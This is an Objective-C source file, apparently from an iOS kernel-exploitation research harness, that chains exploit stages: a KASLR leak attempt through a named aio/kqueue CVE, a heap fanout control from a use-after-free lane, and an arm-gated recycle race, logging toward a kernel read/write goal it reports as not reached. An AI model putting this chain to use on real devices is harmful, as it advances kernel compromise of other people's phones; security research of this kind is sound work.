//
//  P200ChainSequencer.m — the HONEST chain sequencer (12/24, 24C65). v1.
//
//  One tap = the proven NON-DESTRUCTIVE lanes in order, each stage gated
//  with its own receipt and exact stop-reason. NO KRW CLAIMS — the ladder
//  ends "KRW: NOT ACHIEVED (stage N reason)" until the phone itself
//  proves otherwise via kread32(kbase)==MH_MAGIC_64 (NOT this probe).
//
//  S1  KASLR attempt: P063 aio kn_sdata (CVE-2026-84530). The class banner
//      says FIXED in 26.7/27 — expected zero on 24C65; the tap proves it
//      per-boot and files the honest negative. Parse: heap hits, kptrs.
//  S2  Fanout control: the p199 stage-A recipe (deterministic 19/19).
//      Receipt the msgh_id + the G-words band scan. This is the WRITE-
//      PRONG CONTROL — not a write.
//  S3  Recycle-capture: the p198 field-reflection race — ONLY if
//      Documents/p200_arm.txt exists. Self-armed, panic-possible, one
//      tap per force-quit (the sequencer refuses without its arm file;
//      p198's own arm file still governs its marker write).
//  The sequencer runs the lanes it can and reports exactly where the
//  chain stands. It does NOT arm, does NOT remaining-fire, does NOT
//  process-kill: p198's marker write and p199 stage B keep their own
//  arm files as the gates.
//

#import "P200ChainSequencer.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "P007Board.h"
#import "P063AioKqueueLeak.h"
#import "P199DanglingOwner.h"
#import "P198ZombieFieldReflect.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>

#define P200_BUILD @"p200-chain-sequencer-v1"
static int g_fd = -1;
static void L(NSString *s) {
    const char *c = s.UTF8String;
    if (g_fd >= 0 && c) { write(g_fd, c, strlen(c)); write(g_fd, "\n", 1); fcntl(g_fd, F_FULLFSYNC); }
}

@implementation P200ChainSequencer

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"";
    g_fd = open([[docs stringByAppendingPathComponent:@"p200_chain_log.txt"] UTF8String],
                O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^O)(NSString *) = ^(NSString *s) { [log appendString:s]; [log appendString:@"\n"]; L(s); };

    O([NSString stringWithFormat:@"=== p200 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P200_BUILD]);
    O([NSString stringWithFormat:@"machine %@  os %@",
       [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?"]);
    O(@"HONEST CHAIN SEQUENCER: S1 KASLR (p063) -> S2 fanout control (p199 stage A) "
      @"-> S3 recycle-capture (p198, arm-gated). Verdict = the exact stage where the "
      @"chain stands. hasKread flips ONLY on kread32(kbase)==MH_MAGIC_64.");

    NSString *armP200 = [docs stringByAppendingPathComponent:@"p200_arm.txt"];
    BOOL arm = [[NSFileManager defaultManager] fileExistsAtPath:armP200];
    O([NSString stringWithFormat:@"[arm] S3(recycle-capture) %@ (Documents/p200_arm.txt %@)",
       arm ? @"INCLUDED" : @"SKIPPED (safe)", arm ? @"present" : @"absent"]);

    NSMutableString *verdict = [NSMutableString stringWithString:@"KRW: NOT ACHIEVED — "];

    /* ---------- S1: the KASLR attempt (p063) ---------- */
    O(@"[S1] === KASLR attempt: p063 aio kn_sdata (CVE-2026-84530, FIXED 26.7/27 — expected zero on 24C65) ===");
    NSString *s1 = [P063AioKqueueLeak tap] ?: @"";
    NSString *s1head = s1.length > 400 ? [s1 substringToIndex:400] : s1;
    O([NSString stringWithFormat:@"[S1] body head: %@", s1head]);
    int kptrHits = 0, heapHits = -1;
    /* kptr scan: kernel-image-shape qwords in the p063 body */
    {
        NSRegularExpression *re = [NSRegularExpression regularExpressionWithPattern:@"0xfffffe[0-9a-f]{6}"
                                                                            options:0 error:nil];
        kptrHits = (int)[re numberOfMatchesInString:s1 options:0 range:NSMakeRange(0, s1.length)];
    }
    {   /* heap-hits line from the p063 verdict */
        NSRange r = [s1 rangeOfString:@"heap hits="];
        if (r.location != NSNotFound) {
            NSString *tail = [s1 substringFromIndex:r.location + 10];
            heapHits = tail.intValue;
        }
    }
    BOOL s1pass = (kptrHits > 0 || heapHits > 0);
    O([NSString stringWithFormat:@"[S1] kptr-hits=%d heapHits=%d -> %@",
       kptrHits, heapHits, s1pass ? @"*PASS — decode on the Mac (kptr_decode.py)*" : @"negative (EXPECTED: class fixed on 27.3)"]);
    if (!s1pass) [verdict appendString:@"no slab-leak kptr at S1 (class fixed 27.3); "];
    [[P007Board shared] recordReceipt:@"p200_s1_kaslr"
                               detail:[NSString stringWithFormat:@"p063 heap=%d kptr=%d — %@",
                                       heapHits, kptrHits,
                                       s1pass ? @"candidate — decode" : @"negative (class fixed 26.7/27)"]
                              artifact:@"p200_chain_log.txt"
                               source:@"p200"];

    /* ---------- S2: the fanout control (p199 stage A) ---------- */
    O(@"[S2] === fanout control: p199 stage-A recipe ===");
    NSString *s2 = [P199DanglingOwner tap] ?: @"";
    NSRange rr = [s2 rangeOfString:@"=== CLEAN-FANOUT RECEIPT"];
    NSRange rb = [s2 rangeOfString:@"kernel-band qwords in body="];
    int band = -1;
    if (rb.location != NSNotFound) {
        NSString *tail = [s2 substringFromIndex:NSMaxRange(rb)];
        NSScanner *sc = [NSScanner scannerWithString:tail];
        [sc scanString:@"body=" intoString:nil];
        [sc scanInt:&band];
    }
    BOOL s2pass = (rr.location != NSNotFound);
    O([NSString stringWithFormat:@"[S2] receipt=%@ band=%d -> %@",
       s2pass ? @"YES (deterministic)" : @"no", band,
       band > 0 ? @"*ORACLE DELIVERED — the G-words carry kernel-band words*" : @"band=0 (fresh-page record; the recycle chase continues)"]);
    if (s2pass && band < 0) [verdict appendString:@"fanout control ok, zero oracle band; "];
    if (!s2pass) [verdict appendString:@"fanout control FAILED this tap; "];

    /* ---------- S3: the recycle-capture (arm-gated) ---------- */
    if (arm) {
        O(@"[S3] === recycle-capture: p198 field-reflection race (ARMED; panic-possible; one tap per force-quit) ===");
        NSString *s3 = [P198ZombieFieldReflect tap] ?: @"";
        NSRange rc = [s3 rangeOfString:@"captured=YES"];
        NSRange rf = [s3 rangeOfString:@"FOREIGN-LIVE RECYCLE"];
        BOOL cap = (rc.location != NSNotFound);
        O([NSString stringWithFormat:@"[S3] captured=%@ foreign-live-recognised=%@ -> %@",
           cap ? @"YES" : @"no", (rf.location != NSNotFound) ? @"yes" : @"no",
           cap ? @"*pull the capture-time dump + the bin; the marker-write discriminator is p198's own next step*"
               : @"no capture this roll (re-tap re-rolls)"]);
        BOOL foreignLabel = (rf.location != NSNotFound);
        if (foreignLabel) [verdict appendString:@"S3 p198 reported strict foreign-label (still requires cross-process verify); "];
        else if (cap) [verdict appendString:@"S3 p198 capture roll held an ambiguous/self-marker capture (NOT proven foreign — hasKread NO); "];
        [[P007Board shared] recordReceipt:@"p200_s3_recycle"
                                   detail:foreignLabel ? @"p198 strict foreign label emitted (unverified cross-process)" : (cap ? @"p198 ambiguous capture (self-marker/dims gate — not claimed foreign)" : @"no capture this roll")
                                  artifact:@"p200_chain_log.txt"
                                   source:@"p200"];
    } else {
        O(@"[S3] skipped (no p200_arm.txt) — run the dedicated p198 tap for the capture roll.");
        [verdict appendString:@"S3 not armed (p200_arm.txt absent); "];
    }

    /* ---------- the honest verdict ---------- */
    O([NSString stringWithFormat:@"=== VERDICT: %@ ===", verdict]);
    O([NSString stringWithFormat:@"KRW-lane state: fanout-control deterministic; KASLR lanes on 24C65 = "
                            @"p044 armed ladder (groom first), p199 record-recycle (spray), p084 "
                            @"reclaim-poll, fresh-panic PC/slide extraction. hasKread=NO until the "
                            @"kread32(kbase)==MH_MAGIC_64 gate."]);
    O(@"hasKread=NO. Panic = receipt (.ips first).");
    if (g_fd >= 0) { fcntl(g_fd, F_FULLFSYNC); close(g_fd); }
    return log;
}

@end
